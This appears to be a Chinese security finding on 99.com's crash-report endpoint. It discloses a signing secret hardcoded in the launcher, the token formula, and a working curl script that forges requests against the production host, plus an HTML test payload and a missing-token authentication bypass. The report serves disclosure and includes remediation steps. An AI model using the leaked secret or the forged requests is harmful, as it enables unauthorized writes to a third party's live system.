# 99.com 客户端崩溃上报 msg.php：启动器硬编码 secret → token 可离线伪造（未认证写入）

## 结论
官方 PC 启动器 `eudemons9000001.exe` 内嵌崩溃/错误上报地址 `http://haha.99.com/enmyerrormsg/msg.php` 以及签名密钥常量
`r21fg356212v6246-74s214w35j221s5`。

服务端签名算法：

```
token = md5(client + msg + secret)     # 三段直接拼接，无分隔符，小写十六进制
```

无会话、无 Cookie、无时间戳、无 nonce、无重放保护。持有该二进制的人可以为任意 `client`/`msg` 完全离线计算合法 token，服务端照单受理。

## 前置条件
- 能直连 `http://haha.99.com`（HTTP 即可，不必 TLS）
- secret：`r21fg356212v6246-74s214w35j221s5`（可自行从官方启动器提取，见下）
- 无需账号/会话

## 0) 密钥来源：从 PE 提字符串
```bash
strings -a eudemons9000001.exe | grep -nE 'enmyerrormsg/msg.php|client = %s, msg = %s, token = %s|r21fg356212'
```
连续字面量（实测上下文）：

```
... pLgF\x00\x00\x00\x00fail code %d, msg %s\r\n
b9control channel4e445232419d9f4e3590a66f5607
http://haha.99.com/enmyerrormsg/msg.php
client = %s, msg = %s, token = %s, filename = %s\n
r21fg356212v6246-74s214w35j221s5
```

`client = %s, msg = %s, token = %s` 这一模板直接暴露了参与签名的字段与拼接顺序。

## 1) 基线：确认进入业务逻辑（非前置拦截）
```http
POST /enmyerrormsg/msg.php HTTP/1.1
Host: haha.99.com
Content-Type: application/x-www-form-urlencoded

type=1
```
响应：`HTTP/1.1 200` `{"code":-1,"msg":"msg参数不能为空","data":[]}`

## 2) 对照：证明 token 校验存在
```http
POST /enmyerrormsg/msg.php HTTP/1.1
Host: haha.99.com
Content-Type: application/x-www-form-urlencoded

client=PC&msg=PAX_TEST_1&token=0000&type=1
```
响应：`HTTP/1.1 200` `{"code":-2,"msg":"invalid token","data":[]}`

## 3) 绕过：用二进制内 secret 离线算 token
```bash
SECRET='r21fg356212v6246-74s214w35j221s5'
MSG='PAX_TEST_1'
TOKEN=$(printf '%s' "PC${MSG}${SECRET}" | md5sum | cut -d' ' -f1)
curl -s -X POST http://haha.99.com/enmyerrormsg/msg.php \
     -d "client=PC&msg=${MSG}&token=${TOKEN}&type=1"
```
响应：`HTTP/1.1 200` `{"code":200,"msg":"success","data":{"ip":"<出口IP>"}}`

等价的原始请求：
```http
POST /enmyerrormsg/msg.php HTTP/1.1
Host: haha.99.com
Content-Type: application/x-www-form-urlencoded

client=PC&msg=PAX_TEST_1&token=<md5('PC'+'PAX_TEST_1'+'r21fg356212v6246-74s214w35j221s5')>&type=1
```

## 4) 内容不受限：任意长度 / 含 HTML 的 msg 同样受理
换 `msg` 并同步重算 token，实测三种全部 `code=200 success`：
- `msg=PAX_TEST_2`
- `msg=` 64 个 `A`
- `msg=PAX_output encoding validation<svg/onload=1>`（`type=3`）

## 5) 真假分叉（排除「任意 32 位十六进制即通过」的误判）
| 请求 | 期望回显 | 含义 |
|---|---|---|
| 无 msg（`type=1`） | `code=-1 / msg参数不能为空` | 进入业务层 |
| `token=0000` | `code=-2 / invalid token` | 校验存在 |
| `token=md5("PC"+"PAX_TEST_1"+secret)` 打 `msg=PAX_TEST_1` | `code=200 / success` | 伪造成功 |
| `token=md5("PAX_TEST_2"+"PC"+secret)`（顺序错）打 `msg=PAX_TEST_2` | `code=-2 / invalid token` | 公式顺序敏感 |
| 用 `PAX_TEST_1` 的 token 打 `msg=PAX_TEST_2` | `code=-2 / invalid token` | msg 参与签名 |

## 影响面与上限
- 未认证者可向生产崩溃/错误上报管道写入任意内容：伪造客户端版本、机器信息、错误文本。
- 污染崩溃统计、错误聚合、告警（告警噪声）；若上游按 `msg` 解析/展示，可能造成布局破坏或日志注入。
- 端点**只写不读**：不能读取他人数据、不能建立会话、不能取得服务器权限。
- 上限：未观测到落库后的展示端，存储型/日志注入的实际效果未证实。

## 失败与边界（实测观察）
- `msg` 含单引号 → HTTP 502（约 5.0s，后端异常），别拿它当判据
- SLEEP/引号类注入 payload → HTTP 405 / 2657B，云 WAF 拦截 → 本面未验证出注入/存储型
- 验证时用纯字母数字标记串（`PAX_TEST_1` 等），一次一条，避免污染生产数据

## 同接口的另一更强缺陷
「token 参数缺失/为空即跳过鉴权」：不带 `token` 或 `token=` 空串直接 `code=200 success`，连 secret 都不需要。见知识库条目 `99com-haha-enmyerrormsg-msg-token-missing-skip-auth-anon-wri`（finding #473）。两者可作双判据：若缺失 token 仍 200，说明该面比硬编码 secret 更容易利用。

## 修复建议
1. 更换启动器内硬编码 secret，改为按版本/设备动态下发或非对称签名。
2. 上报请求增加时间戳 + nonce + 服务端限流/去重，绑定合法客户端设备/版本。
3. `token` 缺失/空值一律拒绝，不得视为免校验。
4. `msg`/`client`/`filename` 做长度与字符集白名单；写库参数化；展示端 HTML 转义。
5. 该写入端点纳入统一鉴权网关并记录审计日志。
